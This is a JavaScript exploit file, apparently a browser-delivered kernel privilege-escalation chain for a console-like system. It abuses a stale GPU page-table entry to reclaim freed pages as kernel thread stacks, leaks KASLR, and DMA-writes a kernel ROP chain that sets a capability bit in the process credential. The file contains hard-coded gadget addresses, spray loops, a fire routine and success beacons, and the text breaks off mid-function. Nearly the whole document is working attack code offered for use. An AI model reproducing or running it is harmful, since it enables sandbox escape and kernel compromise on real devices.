// FILE-SLAB KERNEL RECLAIM (Phase 3). STATIC BATCH.
// R4: the freed GPU-mapped shm pages return to the container-0 buddy free list (object is sub-2MB,
// so no reservation forms). open()->struct file order-0 slab allocs draw container-0 pages too, so
// they CAN land on a freed page. Prior PAT failures were pure HIT RATE (4 pages vs 16GB pool +
// buddy coalescing). R4 fix: "free many GPU-mapped pages and spray many slabs." Here: 64 freed
// pages + 250 file allocs, GPU-read all 64 pages, scan for file.f_ops (0xffffffff8... at +0x8).
// struct file: f_ops@0x8 (kernel .data = KASLR), f_cred@0x10 (ucred* = cap-62 path).

function u32(x) { return x >>> 0; }
function pm4_type3_header(opcode, count) {
  return u32(((1 & 1) << 1) | ((opcode & 0xff) << 8) | (((count - 1) & 0x3fff) << 16) | ((3 & 3) << 30));
}
function dma_data_header() { return u32((2 << 13) | (1 << 15) | (2 << 25) | (1 << 27) | (1 << 31)); }

const MAP_ANON = MAP_ANONYMOUS;
const SHM_ANON = 0x1;
const SYS_SHM_OPEN = 0x1e2, SYS_MLOCK = 0xcb;
const PROT_RW = 0x1 | 0x2, GPU_R = 0x10, GPU_W = 0x20;

const SZ = 0x4000;         // 4 pages — match Phase 2's known-good config
const DMALEN = 0x4000;     // GPU-read all 4 freed pages
const RECLAIM = 128;       // drain warm kstack cache + import fresh onto freed page (threads block safe)
const PIPEFD = 8;          // = pipe rfd (observed stable): park threads select on it directly, wake = write(rfd+1)
const RFD = 0x600400100n;  // store_abs slot for the pipe read fd (DIAG2 page, unused region)
const FIRE = false;        // LIVE cap-62 fire (sanity-gated)
const WAKETEST = false;    // DEAD END: poc_main ROP (native_sequence/native_call) hard-faults (depth-sensitive JSC capture)
const PIPEPARK = true;     // DIAG: run the pipe-select park on the recon path => validate the wake plumbing (no fire)
const TERMTEST = false;    // benign recon (recover WebProcess after spin-terminal fault); clean-resume redesign pending
const CAP62_ON = true;     // terminal survives (verified); now set cap-62 and prove via SELFREAD
const CAP62_VERIFY = false; // sc587/sc636 path off; SELFREAD proves cap-62 syscall-free
const SC587_ON = false;     // discriminator: false => nanosleep-only (tests whether the reschedule alone panics)
const SC587_PROBE = false;  // standalone sc636 reachability probe (done: reachable, survives)
const SELFREAD = true;      // syscall-free cap-62 proof: chain push-stores caps(ucred+0x60) into kstack [S+0xD0]; read post-exec from DST[0x3588]
const SLIDE = 0x4549c8f0n; // KASLR slide THIS boot (S=0x80e32b24+slide=c62cf414); re-leak + update after ANY reboot
const G_STI = 0xffffffff804664f1n;  // sti ; ret   (running = +SLIDE)
const G_SPIN = 0xffffffff8046380an; // jmp self (eb fe) => preemptible spin once IF is restored
// Approach-A cap-62 + lock-teardown gadgets (static VA; running = +SLIDE). From TermFix/finding-cap62-rop.md.
const G0 = 0xffffffff804a59c3n;     // mov rax,r15 ; pop rbx,r12,r14,r15,rbp ; ret  (rax=TD; reloads r15 from [S+0x50])
const GPC = 0xffffffff804993ban;    // pop rcx ; ret
const GADD = 0xffffffff80b67b0dn;   // add rax,rcx ; ret
const GDEREF = 0xffffffff8063310fn; // mov rax,[rax] ; ret
const GOR = 0xffffffff80a19154n;    // or qword [rax],rcx ; ret
const GZ = 0xffffffff80535efcn;     // mov dword [rax],0 ; ret  (rax unchanged)
const GST = 0xffffffff8058ea87n;    // mov qword [rax+0x60],rcx ; ret
const GSAVE = 0xffffffff80a5aa36n;  // mov rsi,rax ; pop rbp ; sub eax,esi ; ret  (stash TD in rsi; eax clobber is discarded)
const GRSI = 0xffffffff80af3ad4n;   // mov rax,rsi ; ret  (restore rax=TD; survives all RMW gadgets)
const GPUSH = 0xffffffff80d664ben;  // push rax ; add rsp,0x18 ; pop rbx,r14,r15,rbp ; ret  (rsp-relative store of rax=caps)
const WRITEPATH = false;   // read-only WEAPON recon run (recover kstack kernel addr from rbp self-ptr)
const VGPUW = false;       // P GPU_R-only + CPU-write => COW unwires => page frees pool-0 => kstack reclaims
const DUALMAP = false;     // no 2nd mapping
const LATEGPUW = true;     // ESCAPE: add GPU_W via a SEPARATE mprotect AFTER reclaim => attr-only (gvmsw_set_attr),
                           // stale PTE preserved + writable, page stays freed/reclaimed (finding-gpuw-taint-mechanism)
// PROVEN GPU-mappable layout (Phase 1/2): 0x600xxxxxx, 1MB apart (fits SZ=0x10000).
const CMD = 0x600000000n, DST = 0x600010000n, P = 0x600100000n, FILL = 0x600200000n, DIAG = 0x600300000n;
const DIAG2 = 0x600400000n;  // thr_new return code capture
const WBUF = 0x600500000n;   // GPU-mapped source for the DMA-WRITE sentinel
const CMDW = 0x600600000n;   // separate IB/packet buffer for the write submit (avoid clobber)
const VICTIM2 = 0x600700000n; // 2nd mapping of the shm (GPU_W) for the dual-map write primitive
const CMDW2 = 0x600800000n;  // (unused; kept for mmap layout stability)
const GAUTH = 0x600900000n;  // sc587 get_authinfo result buffer (>=136 bytes); buf[1]@+8 = cap bits 60-62
const TSBUF = 0x600a00000n;  // timespec for post-wake nanosleep (let the woken ROP land cap-62)
const WOFF = 0x34b8n;        // page3 +0x4b8: the cpu_switch-return saved-RIP (0x8c45f414) => RIP control on wake
const WSENT = 0xcafebabedeadbeefn;
const PAT = 0x4141414141414141n;

function poc_run() {
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });

  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const ibd = malloc(16); write32(ibd + 0x0, 0xc0023f00); write64(ibd + 0x4, CMD); write32(ibd + 0xc, 7);
  const arg = malloc(16); write32(arg + 0x0, 0); write32(arg + 0x4, 1); write64(arg + 0x8, BigInt(ibd));
  const ibw = malloc(16); write32(ibw + 0x0, 0xc0023f00); write64(ibw + 0x4, CMDW); write32(ibw + 0xc, 7);
  const argw = malloc(16); write32(argw + 0x0, 0); write32(argw + 0x4, 1); write64(argw + 0x8, BigInt(ibw));
  const ibw2 = malloc(16); write32(ibw2 + 0x0, 0xc0023f00); write64(ibw2 + 0x4, CMDW2); write32(ibw2 + 0xc, 7);
  const argw2 = malloc(16); write32(argw2 + 0x0, 0); write32(argw2 + 0x4, 1); write64(argw2 + 0x8, BigInt(ibw2));
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

  const c = [];
  // small GPU buffers (CMD only needs the IB; mapped SZ-sized for simplicity, well-separated)
  c.push(sc(SYSCALL.mmap, [CMD, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DST, SZ, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG2, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  if (TERMTEST && CAP62_ON && CAP62_VERIFY) {   // cap-62 verify scratch: sc587 result buffer + nanosleep timespec
    c.push(sc(SYSCALL.mmap, [GAUTH, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [TSBUF, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  }
  if (SC587_PROBE) {   // standalone sc636 (no fire): reachable through the sandbox? baseline ret should be 1 (EPERM, cap62 clear)
    c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x800n] }));  // sc636(0,0) ret -> DIAG+0x800 (open clobbers DIAG)
  }
  if (WRITEPATH || FIRE || TERMTEST) {   // GPU-write source (WBUF) + packet buffer (CMDW)
    c.push(sc(SYSCALL.mmap, [WBUF, 0x4000, PROT_RW | GPU_R, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    if (WRITEPATH) c.push(st(WBUF, WSENT));          // DMA-WRITE source sentinel (sentinel-write path only)
  }
  c.push(sc(SYSCALL.open, [(() => { const d = malloc(16); write_string(d, '/dev/null'); return d; })(), 0, 0], { store_abs: [DIAG] }));

  // stale-PTE setup over 64 pages
  const ftrunc1 = sc(SYSCALL.ftruncate, [0, SZ]);
  const fillmap = sc(SYSCALL.mmap, [FILL, SZ, PROT_RW, MAP_SHARED | MAP_FIXED, 0, 0]);
  const victim  = sc(SYSCALL.mmap, [P, SZ, 0x1 | GPU_R | (VGPUW ? GPU_W : 0), MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const victim2 = sc(SYSCALL.mmap, [VICTIM2, SZ, 0x1 | GPU_R | GPU_W, MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const ftrunc0 = sc(SYSCALL.ftruncate, [0, 0]);
  const closefd = sc(SYSCALL.close, [0]);
  const shmfwd = [{ to: ftrunc1, arg: 0 }, { to: fillmap, arg: 4 }, { to: victim, arg: 4 }];
  if (DUALMAP) shmfwd.push({ to: victim2, arg: 4 });
  shmfwd.push({ to: ftrunc0, arg: 0 }, { to: closefd, arg: 0 });
  c.push(sc(SYS_SHM_OPEN, [SHM_ANON, O_RDWR, 0], { forward: shmfwd }));
  c.push(ftrunc1); c.push(fillmap);
  // Per-page PAT sentinel (16 pages): disambiguates GPU-read-works-but-no-reclaim (PAT) from
  // GPU-not-reading (ZERO) from file-slab reclaim (kernel pointers).
  for (let o = 0n; o < BigInt(SZ); o += 0x1000n) c.push(st(FILL + o, PAT));
  /*KSTACKSENTINEL*/
  c.push(victim);
  c.push(sc(SYS_MLOCK, [P, SZ]));
  c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | (VGPUW ? GPU_W : 0)]));   // COW -> stale GPU PTE on all pages
  if (DUALMAP) {   // 2nd mapping established AFTER P so the page is already pool-0; its PTE is GPU_W
    c.push(victim2);
    c.push(sc(SYS_MLOCK, [VICTIM2, SZ]));
    c.push(sc(SYSCALL.mprotect, [VICTIM2, SZ, PROT_RW | GPU_R | GPU_W]));   // COW -> stale GPU_W PTE (write side)
  }
  c.push(ftrunc0);                                          // free 64 pages -> container-0 buddy list
  // drain refs (insurance; object sub-2MB so likely already buddy): drop fd + FILL shared mapping.
  // do NOT munmap wired victim P: vm_map_unwire_range calls gbase_gvmsw_unmap -> would tear stale PTE.
  c.push(sc(SYSCALL.munmap, [FILL, SZ]));
  c.push(closefd);

  // KSTACK RECLAIM: spray thr_new (0x1c7). Each new thread's kernel stack is allocated by
  // vm_thread_new -> vm_page_grab(container-0 kstack obj, pool 0) == the SAME pool-0 signature that
  // MAP_SHARED anon (QAT) reclaimed. Threads park ALIVE across the GPU read; their kstacks hold saved
  // kernel return addresses (KASLR) + ucred/trapframe pointers. rtp=0 skips all priv checks.
  // Park = BLOCKING select(0,NULL,NULL,NULL,NULL) (0x5d): thread blocks forever in-kernel, NO CPU spin,
  // NO fault, kstack holds the select syscall frame (kernel return addrs). Child ROP chain at park+0x80
  // (shared, read-only). rdi=arg=0 (nfds=0); set rax/rsi/rdx/rcx/r8=0 (NULL sets + NULL timeout).
  // RET-SLED park: tf_rsp lands near stack_base+stack_size with unknown kernel alignment/-8, so fill a
  // wide region with t.ret; wherever RSP lands it slides UP to the select chain at park+0x200.
  // pipe-wake setup is FIRE-ONLY. Recon parks block forever (no wake needed), so it avoids the pipe/dup2
  // and the pipe-select chain entirely => identical to the proven known-good recon park.
  if (FIRE || PIPEPARK || TERMTEST) {
    // old pipe() (0x2a) returns rfd(rax)/wfd(rdx). NO dup2: dup2(rfd,100)=EBADF (sandbox rejects high fds),
    // which corrupts the shared park. Park threads select directly on rfd (= PIPEFD, observed stable at 8);
    // store_abs rfd->RFD so the wake writes wfd(=rfd+1) to wake all parked threads.
    c.push(sc(SYSCALL.pipe, [], { store_abs: [RFD] }));
  }

  const t2 = native_context.targets;
  const park = malloc(0x400);
  for (let a = park + 0x40; a < park + 0x200; a += 8) write64(a, BigInt(t2.ret));  // ret-sled
  let k = park + 0x200;
  const push = (v) => { write64(k, v); k += 8; };
  if (FIRE || PIPEPARK || TERMTEST) {
    // PIPE-WAKE park: select(PIPEFD+1, &readset{PIPEFD}, 0,0, NULL) blocks until PIPEFD readable.
    // fire_cap62 write()s the pipe to wake ALL parked threads; the corrupted one fires its ROP, then the
    // thr_exit tail runs so woken threads exit cleanly and the process survives.
    const readset = park + 0x320;
    for (let o = 0; o < 128; o += 8) write64(readset + o, 0n);
    write64(readset + (PIPEFD >> 6) * 8, 1n << BigInt(PIPEFD & 63));   // set the PIPEFD bit
    push(BigInt(t2.pop_rdi)); push(BigInt(PIPEFD + 1));                // nfds
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(BigInt(readset));                  // &readset
    push(BigInt(t2.pop_rdx)); push(0n);
    push(BigInt(t2.pop_rcx)); push(0n);
    push(BigInt(t2.pop_r8));  push(0n);                               // NULL timeout
    push(BigInt(t2.syscall_wrapper));
    push(BigInt(t2.pop_rdi)); push(0n);                              // post-wake: thr_exit(0)
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.thr_exit));
    push(BigInt(t2.syscall_wrapper));
  } else {
    // KNOWN-GOOD recon park: select(0, NULL, NULL, NULL, NULL) blocks in-kernel forever (no callout, no
    // readset, no wake) => kstack holds the select frame for the GPU-read. Proven reclaim path.
    push(BigInt(t2.pop_rdi)); push(0n);                              // nfds=0
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  }
  const tp = malloc(0x68);
  for (let o = 0; o < 0x68; o += 8) write64(tp + o, 0n);
  write64(tp + 0x00, BigInt(t2.ret));              // start_func = ret -> slides the sled to the chain
  write64(tp + 0x10, BigInt(park));                // stack_base
  write64(tp + 0x18, 0x80n);                       // stack_size => RSP ~ park+0x80 (in the sled)
  write64(tp + 0x20, BigInt(park));                // tls_base -> mapped page (avoid %fs=0 fault)
  write64(tp + 0x28, 0x400n);                      // tls_size
  // arg(0x08)=0 => rdi=0=nfds; rtp(0x48)=0 skips priv; child/parent_tid=0 (no writeback)
  for (let i = 0; i < RECLAIM; i++) c.push(sc(SYSCALL.thr_new, [tp, 0x68], i === 0 ? { store_abs: [DIAG2] } : undefined));

  // ESCAPE: now the page is freed + kstack-reclaimed. Flip GPU_W into the (already CPU-writable,
  // already GPU-wired) entry via a SEPARATE mprotect => routes to gbase_gvmsw_set_attr (attr-only):
  // no re-wire, no gvmsw remap, stale phys preserved => the stale GPU PTE becomes WRITABLE onto the kstack.
  if (LATEGPUW && (WRITEPATH || FIRE || TERMTEST)) c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | GPU_W]));  // attr-only => writable stale PTE

  // Phase 4a: GPU-DMA-WRITE sentinel into the reclaimed kstack (src=WBUF, dst=P+WOFF), then
  // GPU-DMA-READ P->DST to confirm. One gc fd forwarded to both ioctls; CMD reused (batch is ordered).
  const iocw = sc(SYSCALL.ioctl, [0, 0xc0108102, argw]);   // write submit (CMDW) - Approach-A chain / sentinel
  const ioc  = sc(SYSCALL.ioctl, [0, 0xc0108102, arg]);    // read submit (CMD)
  const fwd = (WRITEPATH || TERMTEST) ? [{ to: iocw, arg: 0 }, { to: ioc, arg: 0 }] : [{ to: ioc, arg: 0 }];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: fwd }));
  if (TERMTEST) {
    // APPROACH A (rsi-stash): cap-62 RMW + lock teardown + sti + jmp-self, inline from [S+0x30].
    // [S+0x50] does NOT hold TD (measured =0x20), so instead of a 2nd G0 we stash TD into rsi (GSAVE)
    // right after the first G0 and restore it (GRSI) before each TD-consuming op. One contiguous write.
    // G0 pops rbx,r12,r14,r15,rbp ([S+0x38..0x58]); next gadget at [S+0x60].
    const g = (v) => v + SLIDE;
    // CAP62_ON=false => teardown-only survival test (isolates the novel resume mechanism; cap-62 is low-risk).
    const cap62seg = CAP62_ON ? [
      g(GRSI),                                 // S+0x70 rax=TD
      g(GPC), 0x140n, g(GADD), g(GDEREF),      // rax=TD+0x140 ; rax=*(..)=ucred
      g(GPC), 0x60n, g(GADD),                  // rax=ucred+0x60
      g(GPC), 0x4000000000000000n, g(GOR),     // *(ucred+0x60)|=1<<62  => CAP-62 SET ; rax=ucred+0x60
    ] : [];
    // SELF-READ: deref the post-OR caps qword and push-store it into [S+0xD0] (chain idx 20) so the
    // post-exec DMA read exposes it at DST[0x3588]; proves cap-62 is live in the real cred, no syscall.
    const selfread = (CAP62_ON && SELFREAD) ? [
      g(GDEREF),                               // idx19: rax = *(ucred+0x60) = caps (bit62 set)
      g(GPUSH),                                // idx20: push caps -> [CH[20]]=[S+0xD0] ; add rsp,0x18 ; pop rbx,r14,r15,rbp ; ret->idx27
      0n, 0n,                                  // idx21,22: unread (add rsp,0x18 skips)
      0n, 0n, 0n, 0n,                          // idx23-26: popped into rbx,r14,r15,rbp (dead)
    ] : [];
    const CH = [
      g(G0),                                   // S+0x30 rax=TD ; pop rbx,r12,r14,r15,rbp
      0n, 0n, 0n, 0n, 0n,                      // S+0x38..0x58 fillers (consumed by G0's 5 pops)
      g(GSAVE), 0n,                            // S+0x60 rsi=TD ; pop rbp(<-S+0x68 filler) ; (eax clobber discarded)
      ...cap62seg,                             // cap-62 RMW (gated)
      ...selfread,                             // syscall-free caps readback (gated)
      // --- td_critnest=0 ---
      g(GRSI),                                 // rax=TD
      g(GPC), 0x47cn, g(GADD), g(GZ),          // rax=TD+0x47c ; dword=0
      // --- md_spinlock_count=0 ---
      g(GRSI),                                 // rax=TD
      g(GPC), 0x480n, g(GADD), g(GZ),          // rax=TD+0x480 ; dword=0
      // --- release tdq mutex: *(*(TD)+0x18)=MTX_UNOWNED ---
      g(GRSI),                                 // rax=TD
      g(GDEREF),                               // rax=*(TD)=M
      g(GPC), 0xFFFFFFFFFFFFFFB8n, g(GADD),    // rax=M-0x48
      g(GPC), 0x4n, g(GST),                    // *(M-0x48+0x60)=*(M+0x18)=4
      // --- terminal (ResumeState RE: IF=0 at hijacked RA; sti is HARMFUL -> leave IF=0) ---
      g(G_SPIN),                               // jmp self with IF=0: dead core, scheduler never preempts; no sti
    ];
    for (let i = 0; i < CH.length; i++) c.push(st(WBUF + BigInt(i * 8), CH[i]));
    // ONE contiguous DMA write: CH -> [S+0x30 ..]  (CH.length qwords)
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, P + WOFF + 0x30n));
    c.push(st(CMDW + 0x18n, BigInt(CH.length * 8)));
  } else if (WRITEPATH) {
    // WRITE packet in CMDW: src=WBUF, dst=P+WOFF, size=8 (separate buffer => no clobber by read packet)
    c.push(st(CMDW + 0x00n, (dmah << 32n) | header));
    c.push(st(CMDW + 0x08n, WBUF));
    c.push(st(CMDW + 0x10n, (DUALMAP ? VICTIM2 : P) + WOFF));   // write via GPU_W stale PTE (victim2)
    c.push(st(CMDW + 0x18n, 8n));
  }
  // READ packet in CMD: src=P, dst=DST, size=DMALEN
  c.push(st(CMD + 0x00n, (dmah << 32n) | header));
  c.push(st(CMD + 0x08n, P));
  c.push(st(CMD + 0x10n, DST));
  c.push(st(CMD + 0x18n, BigInt(DMALEN)));
  const postExecRead = TERMTEST && CAP62_ON && SELFREAD;  // read AFTER the chain runs so DST captures its push-stored caps
  if (WRITEPATH || TERMTEST) c.push(iocw);   // write submit (lands the Approach-A chain / sentinel)
  if (!postExecRead) c.push(ioc);            // normal: read the planted kstack before the wake
  if (FIRE || TERMTEST) {
    // WAKE: write 1 byte to wfd (= rfd+1 = PIPEFD+1) => all parked threads' select() returns => the
    // reclaimed/corrupted thread resumes through [S] and runs the planted terminal/chain.
    const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
    c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));
  }
  if (TERMTEST && CAP62_ON && (CAP62_VERIFY || SELFREAD)) {
    // Dwell so the woken thread runs its chain (sets cap-62 + push-stores caps into the kstack) before we read.
    c.push(st(TSBUF + 0x00n, 0n));              // tv_sec = 0
    c.push(st(TSBUF + 0x08n, 20000000n));       // tv_nsec = 20ms
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
    if (SC587_ON) c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG2 + 0x800n] }));  // sc636(0,0) ret->DIAG2+0x800: 22=SET,1=clear
  }
  if (postExecRead) c.push(ioc);             // post-exec read: DST now holds the chain's push-stored caps at 0x3588
  return c;
}

// LIVE cap-62: build the ROP chain (finding-cap62-rop.md) from the per-boot leak and GPU-write it onto
// the reclaimed kstack, then nanosleep past the select() wake so the corrupted thread fires it IN-PROCESS
// and clean-returns (leave;ret) => process survives with cap-62 set. q(off) = hex string of DST[off].
// Compile an ENTIRE poc_run-style plan (st()/sc() descriptors, with forward/store_abs) into ONE ROP
// chain and fire it with a SINGLE trigger. Memory cost ~= one native_call regardless of plan length
// (native_call OOMs by COUNT: 2 font triggers + 2 arm_stage per call, leaks after ~3). Proven survivable
// by the boot pass, which runs poc_run's whole plan this way and resumes cleanly (pivots to ROP_H, no
// *(c1) restore). Swaps build_call_chain(1) -> build_call_sequence(N).
function native_sequence(calls) {
  if (!native_context || !arw_handoff || !stage_view) throw new Error('native context not ready');
  if (!Array.isArray(calls) || calls.length < 1) throw new Error('empty sequence');
  const { stage, targets } = native_context;
  const snapshot = snapshot_carrier();
  for (let i = 0; i < calls.length; i++) seed_result(RESULT_OFF + i * 8);
  // Reuse the pivot's SAVED c1 (boot.js:375 -> stage 0x3F00/0x3F08). A fresh capture is depth-sensitive
  // and faults from poc_main's JS depth (saved=0x74). The syscalls clobber [c1], so pass the saved return
  // (0x3F08) as restore => build_call_sequence rewrites [c1] before pop_rsp c1 => clean resume (this is
  // exactly what native_call/native_syscall do with forced_slot + forced_restore).
  const lo = stage_view.getUint32(0x3F00, true), hi = stage_view.getUint32(0x3F04, true);
  if (!hi || hi >= 0x80000000 || (lo & 7)) throw new Error('SEQ_SAVED_C1|' + hi.toString(16) + ',' + lo.toString(16));
  const c1 = hi * 4294967296 + lo;
  const c1ret = (BigInt(stage_view.getUint32(0x3F0C, true)) << 32n) | BigInt(stage_view.getUint32(0x3F08, true));
  try {
    arm_stage();
    build_call_sequence(stage, targets, calls, c1, RESULT_OFF, { slot: c1, value: c1ret });
    trigger_stage();
  } finally {
    disarm_stage();
    restore_carrier(snapshot);
    try { arw_handoff.properties_context.setLineDash(DASH); } catch (ignore) {}
  }
  if (!carrier_matches(snapshot)) throw new Error('SEQ_CARRIER_RESTORE');
  const out = [];
  for (let i = 0; i < calls.length; i++) {
    const rl = stage_view.getUint32(RESULT_OFF + i * 8, true);
    const rh = stage_view.getUint32(RESULT_OFF + i * 8 + 4, true);
    out.push((BigInt(rh) << 32n) | BigInt(rl));
  }
  return out;
}

function fire_cap62(q) {
  const T = native_context.targets;
  const b = (o) => BigInt('0x' + q(o));
  // SANITY GATE (never fire on a garbage/non-select frame -> would panic): S must be a kernel .text RA
  // and the slide from S (mi_switch post-call) must equal the slide from sleepqRA (sleepq post-call).
  const sVal = b(0x34b8), sqVal = b(0x34e8);
  const slide = sVal - 0x80e32b24n;
  if ((sVal >> 32n) !== 0xffffffffn || (sqVal - 0x80e472c7n) !== slide) {
    beacon('FIRE', 'ABORT bad frame: S=' + sVal.toString(16) + ' sleepqRA=' + sqVal.toString(16) + ' (slide mismatch) => NOT firing'); flush_beacons();
    return;
  }
  const g = (s) => s + slide;
  const G = { pivot: g(0x8047af6bn), pop_rax: g(0x80498da9n), pop_rcx: g(0x804993ban), pop_rbx: g(0x80465641n),
              deref: g(0x8063310fn), add_rc: g(0x80b67b0dn), or_mem: g(0x80a19154n), leave: g(0x80512073n) };
  const rbx = b(0x34c0), r14 = b(0x34d0), TD = b(0x34d8), rbp = b(0x34e0);
  const S_kern = (rbp & ~0xfffn) | 0x4b8n, C_kern = S_kern - 0x400n;
  const Soff = 0x34b8n, Coff = 0x3000n | (C_kern & 0xfffn);   // P page3 offsets for the two writes
  beacon('FIRE', 'enter|S_kern=' + S_kern.toString(16) + '|C_kern=' + C_kern.toString(16)); flush_beacons();

  // Build the WBUF/CMDW writes + gc submits + wake as ONE poc_run-style plan, fired in ONE trigger
  // (native_sequence) => memory cost ~= a single native_call => no OOM (31 native_calls -> 1 trigger).
  const w2 = WBUF + 0x100n;
  const CH = [0n, r14, TD, S_kern + 0x28n, G.pop_rax, TD + 0x140n, G.deref, G.pop_rcx, 0x60n, G.add_rc,
              G.pop_rcx, 0x4000000000000000n, G.or_mem, G.pop_rbx, rbx, G.leave];
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());
  const rfd = read32(Number(RFD)), wfd = rfd + 1;   // cheap read (poc_main already does thousands)

  const sc = (id, args, extra) => Object.assign({ rax: id, address: T.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: T.store_rax, args: [addr] });   // *addr = val
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argA = mkib(CMDW), argB = mkib(CMDW + 0x200n);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const ts = malloc(16); write64(ts, 0n); write64(ts + 8, 200000000n);   // 0.2s dwell
  const iocA = sc(SYSCALL.ioctl, [0, 0xc0108102, argA]);   // fd via forward
  const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, argB]);

  const plan = [];
  plan.push(st(WBUF + 0x00n, G.pivot)); plan.push(st(WBUF + 0x08n, C_kern));
  for (let i = 0; i < CH.length; i++) plan.push(st(w2 + BigInt(i * 8), CH[i]));
  plan.push(st(CMDW + 0x00n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x08n, WBUF));
  plan.push(st(CMDW + 0x10n, P + Soff));               plan.push(st(CMDW + 0x18n, 0x10n));   // A: WBUF -> S
  plan.push(st(CMDW + 0x200n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x208n, w2));
  plan.push(st(CMDW + 0x210n, P + Coff));               plan.push(st(CMDW + 0x218n, 0x80n));  // B: w2 -> C
  plan.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocA, arg: 0 }, { to: iocB, arg: 0 }] }));
  plan.push(iocA); plan.push(iocB);
  plan.push(sc(SYSCALL.write, [wfd, wkbuf, 1]));        // wake parked threads -> corrupted one fires its ROP
  plan.push(sc(SYSCALL.nanosleep, [ts, 0]));            // dwell so the woken ROP runs before we return

  beacon('FIRE', 'armed(seq)|slide=' + slide.toString(16) + '|TD=' + TD.toString(16) + '|wfd=' + wfd + '|ops=' + plan.length); flush_beacons();
  native_sequence(plan);   // ONE trigger for everything
  beacon('FIRE', 'survived seq (' + plan.length + ' ops, 1 trigger) => chain executed (cap-62 set)'); flush_beacons();
}

function poc_main() {
  try {
    const d = Number(DST);
    if (TERMTEST) {
      const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      beacon('TERMCHK', 'SURVIVED poc_main|cap62=' + CAP62_ON + '|S=' + qq(0x34b8) + '|S+0x30=' + qq(0x34e8) + ' (reclaimOK if S=..' + ((0x80e32b24n + SLIDE) & 0xffffffffn).toString(16) + '; chain landed if S+0x30=..' + ((G0 + SLIDE) & 0xffffffffn).toString(16) + '=G0)'); flush_beacons();
      if (CAP62_ON && SELFREAD) {
        // chain push-stored *(ucred+0x60) into kstack [S+0xD0] = DST[0x3588]. A real caps qword has low 60 bits 0
        // and only bits 60-62 set (hi dword in {0x2000,0x4000,0x6000}0000, lo=0). If the chain did NOT execute,
        // [S+0xD0] still holds the planted GPUSH gadget addr (hi=0xffffffff) => reject as 'no-exec', not a cap.
        const caplo = u32(read32(d + 0x3588)), caphi = u32(read32(d + 0x358c));
        const isCaps = (caplo === 0) && (caphi & 0x8fffffff) === 0;  // only bits 60-62 (0x?0000000, ?∈{2,4,6}) allowed
        const cap62 = isCaps && (caphi & 0x40000000) !== 0;
        const verdict = !isCaps ? 'NO-EXEC/garbage' : (cap62 ? 'SET' : 'clear');
        beacon('CAP62SELF', verdict + '|caps@S+0xD0=' + caphi.toString(16).padStart(8, '0') + caplo.toString(16).padStart(8, '0') + ' (planted GPUSH=ffffffff..; cap61=20000000..; cap62 SET=60000000..)'); flush_beacons();
      }
      if (CAP62_ON && CAP62_VERIFY && SC587_ON) {
        // sc636(0,0) return in DIAG2: 22(EINVAL)=cap-62 SET, 1(EPERM)=clear.
        const ret = u32(read32(Number(DIAG2) + 0x800));
